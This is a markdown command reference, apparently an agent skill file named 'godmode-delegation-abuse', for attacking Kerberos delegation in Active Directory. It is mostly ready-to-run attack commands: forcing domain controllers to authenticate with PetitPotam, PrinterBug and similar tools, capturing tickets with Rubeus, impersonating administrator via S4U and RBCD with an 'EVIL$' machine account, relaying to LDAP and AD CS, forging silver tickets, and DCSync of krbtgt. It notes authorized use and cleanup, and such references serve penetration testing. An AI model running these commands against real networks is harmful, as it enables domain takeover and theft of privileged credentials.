# Kerberos Delegation Command Arsenal — `godmode-delegation-abuse`

Every delegation primitive end-to-end, the full coercion matrix, and the relay chains — with cleanup. Authorized engagements only: coercion hits real hosts, relay touches LDAP/CS, impersonation compromises privileged accounts. Create machine accounts you delete, impersonate for a safe read, remove every RBCD/delegation change. `SKILL.md` carries the methodology.

Replace `domain.local`, `DC_IP`, `dc`, `target`, `user`, `pass`, listener/attacker IPs as needed.

---

## 0. Enumerate delegation

```powershell
# PowerView
Get-DomainComputer -Unconstrained | select name                         # TRUSTED_FOR_DELEGATION
Get-DomainComputer -TrustedToAuth | select name,msds-allowedtodelegateto # constrained
Get-DomainUser -TrustedToAuth
Get-DomainComputer | ?{$_.'msds-allowedtoactonbehalfofotheridentity'} | select name   # RBCD
```

```bash
# ldapsearch: unconstrained = UAC 0x80000 (524288); constrained = msDS-AllowedToDelegateTo present
ldapsearch ... '(userAccountControl:1.2.840.113556.1.4.803:=524288)' sAMAccountName
ldapsearch ... '(msDS-AllowedToDelegateTo=*)' sAMAccountName msDS-AllowedToDelegateTo
# NetExec
nxc ldap DC_IP -u user -p pass --find-delegation
# MachineAccountQuota (does the domain let you create a computer?)
nxc ldap DC_IP -u user -p pass -M maq
```

---

## 1. Authentication coercion matrix (feeds every relay / unconstrained chain)

```bash
# Coercer — tries every known method automatically (best first choice)
coercer coerce -u user -p pass -d domain.local -t <target> -l <listener-ip>
# PetitPotam (MS-EFSRPC) — CVE-2021-36942; often unauth on older DCs
PetitPotam.py -u user -p pass -d domain.local <listener-ip> <target-dc-ip>
PetitPotam.py <listener-ip> <target-dc-ip>                       # unauth attempt
# PrinterBug / SpoolSample (MS-RPRN) — print spooler
printerbug.py domain.local/user:pass@<target> <listener-ip>
# DFSCoerce (MS-DFSNM)
dfscoerce.py -u user -p pass -d domain.local <listener-ip> <target>
# ShadowCoerce (MS-FSRVP)
shadowcoerce.py -u user -p pass -d domain.local <listener-ip> <target>
# Check which coercion methods a target exposes
coercer scan -u user -p pass -d domain.local -t <target>
```

Point the coerced auth at a **relay** (→ LDAP/ADCS) or your **unconstrained host** (→ capture TGT).

---

## 2. Unconstrained delegation — capture a TGT

```powershell
# On a compromised unconstrained host: monitor and extract incoming TGTs
Rubeus.exe monitor /interval:5 /nowrap /filteruser:dc$
# Coerce the DC to auth to this host (from attacker box):
#   printerbug.py domain.local/user:pass@dc <unconstrained-host>
Rubeus.exe ptt /ticket:<base64-DC-TGT>
mimikatz # lsadump::dcsync /user:domain\krbtgt
```

```bash
# Linux: krbrelayx in unconstrained mode listens for the coerced TGT
krbrelayx.py -aesKey <host-aes>                 # decrypts incoming AP-REQ, extracts TGT
# then use the DC$ TGT for DCSync
export KRB5CCNAME=dc.ccache
secretsdump.py -k -no-pass "domain.local/dc\$@dc.domain.local" -just-dc-user krbtgt
```

---

## 3. Constrained delegation — S4U2self / S4U2proxy

```bash
# Impacket getST: impersonate administrator to the allowed SPN (needs the delegating account creds/hash)
getST.py -spn 'cifs/target.domain.local' -impersonate administrator -dc-ip DC_IP 'domain.local/svc-web:Password123'
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass administrator@target.domain.local        # proof: admin on target
# Alternate-service-name swap: one allowed SPN -> many services on the host
# getST -altservice takes ONE service/SPN per run (Rubeus /altservice accepts a comma list)
getST.py -spn 'cifs/target.domain.local' -impersonate administrator -altservice 'ldap/target.domain.local' -dc-ip DC_IP 'domain.local/svc-web:Password123'
```

```powershell
# Rubeus
Rubeus.exe s4u /user:svc-web /rc4:<NTLM> /impersonateuser:administrator /msdsspn:'cifs/target.domain.local' /ptt
Rubeus.exe s4u /user:svc-web /aes256:<key> /impersonateuser:administrator /msdsspn:'cifs/target' /altservice:ldap,host /ptt
```

**Protocol transition vs Kerberos-only constrained delegation:** S4U2self returns a *forwardable* ticket only when the requesting account has `TRUSTED_TO_AUTH_FOR_DELEGATION` (protocol transition, "use any authentication protocol"), and the impersonated user is not marked sensitive or in Protected Users. Classic S4U2proxy requires that forwardable ticket, so with protocol transition you can impersonate without the user ever authenticating. With Kerberos-only constrained delegation the S4U2self ticket comes back non-forwardable and S4U2proxy to `msDS-AllowedToDelegateTo` fails. The documented workaround (Shamir, *Wagging the Dog*) uses RBCD: S4U2proxy for *resource-based* delegation accepts a non-forwardable ticket and returns a forwardable one. Configure RBCD from an account you control to the constrained-delegation service account, run S4U2self + S4U2proxy against that service to get a forwardable ticket, then pass it as the additional ticket in the constrained S4U2proxy (`getST.py ... -additional-ticket ticket.ccache`, Rubeus `s4u /tgs:`). The older Bronze Bit flag-flip (CVE-2020-17049) is patched; Microsoft moved the fix to enforcement in 2021 updates.

---

## 4. RBCD — the most common modern win

```bash
# 1. Controlled account with an SPN. If MachineAccountQuota>0, create one:
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ss123' -dc-ip DC_IP domain.local/user:pass
# 2. Set RBCD: EVIL$ may act on behalf of others TO the target
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write -dc-ip DC_IP domain.local/user:pass
# 3. S4U: impersonate administrator to the target via EVIL$
getST.py -spn 'cifs/target.domain.local' -impersonate administrator -dc-ip DC_IP 'domain.local/EVIL$:P@ss123'
export KRB5CCNAME=administrator.ccache
nxc smb target.domain.local -k --sam                        # proof: admin on target
# 4. CLEANUP
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action flush -dc-ip DC_IP domain.local/user:pass
addcomputer.py -computer-name 'EVIL$' -delete -dc-ip DC_IP domain.local/user:pass
```

```powershell
# Windows: PowerView writes the attribute, Rubeus S4U
$sid = (Get-DomainComputer EVIL).objectsid
# build an SD with that SID, set msDS-AllowedToActOnBehalfOfOtherIdentity on TARGET, then:
Rubeus.exe s4u /user:EVIL$ /rc4:<hash> /impersonateuser:administrator /msdsspn:cifs/target /ptt
```

**MAQ=0?** Use Shadow Credentials on a writable computer (`godmode-ad-acl-abuse`) to get its hash, or an account you already control as `delegate-from`.

---

## 5. Relay chains (coercion → LDAP / ADCS)

```bash
# Coerce a DC, relay its machine auth to LDAP, set RBCD (needs LDAP signing OFF)
ntlmrelayx.py -t ldap://dc.domain.local --delegate-access --no-dump --no-da
#   then: PetitPotam.py <relay-ip> <dc-ip>
# Coerce a DC, relay to AD CS web enrollment -> DC cert -> DCSync (ESC8, see godmode-adcs-abuse)
certipy relay -target http://ca.domain.local -template DomainController
#   then coerce the DC to the relay
# Relay to LDAPS creating a computer for RBCD
ntlmrelayx.py -t ldaps://dc.domain.local --delegate-access --add-computer 'EVIL$' 'P@ss123'
```

---

## 6. dMSA / BadSuccessor (CVE-2025-53779, Server 2025)

```bash
# With CreateChild/write over an OU (pre-patch / residual). Verify patch state first.
bloodyAD -u attacker -p pass -d domain.local --host DC_IP add dmsa 'EVILDMSA' 'OU=Workstations,DC=domain,DC=local'
# Link to a privileged predecessor (msDS-ManagedAccountPrecededByLink) + supersession state,
# then authenticate as the dMSA and request the KERB-DMSA-KEY-PACKAGE to inherit its keys.
# Tooling: SharpSuccessor (Windows) / bloodyAD / Set-ADServiceAccount.
# CLEANUP: delete the created dMSA object.
bloodyAD -u attacker -p pass -d domain.local --host DC_IP remove object 'CN=EVILDMSA,OU=Workstations,DC=domain,DC=local'
```

---

## 7. Silver ticket via a recovered service key (delegation handoff)

```bash
# With a service account's AES key (from constrained delegation/roast/RBCD), forge a silver ticket
ticketer.py -aesKey <svc-aes256> -domain-sid S-1-5-21-... -domain domain.local -spn cifs/target administrator
# ldap/dc or cifs/dc access often leads to DCSync -> krbtgt -> golden (see godmode-ad-persistence)
```

---

## 8. Cleanup checklist

- Delete every **created machine account** (`EVIL$`) and **dMSA**.
- **Flush** `msDS-AllowedToActOnBehalfOfOtherIdentity` on every target you set.
- Remove any constrained/unconstrained delegation you configured.
- Stop relays/listeners/`Rubeus monitor`.
- Record created SIDs so the client can verify removal.
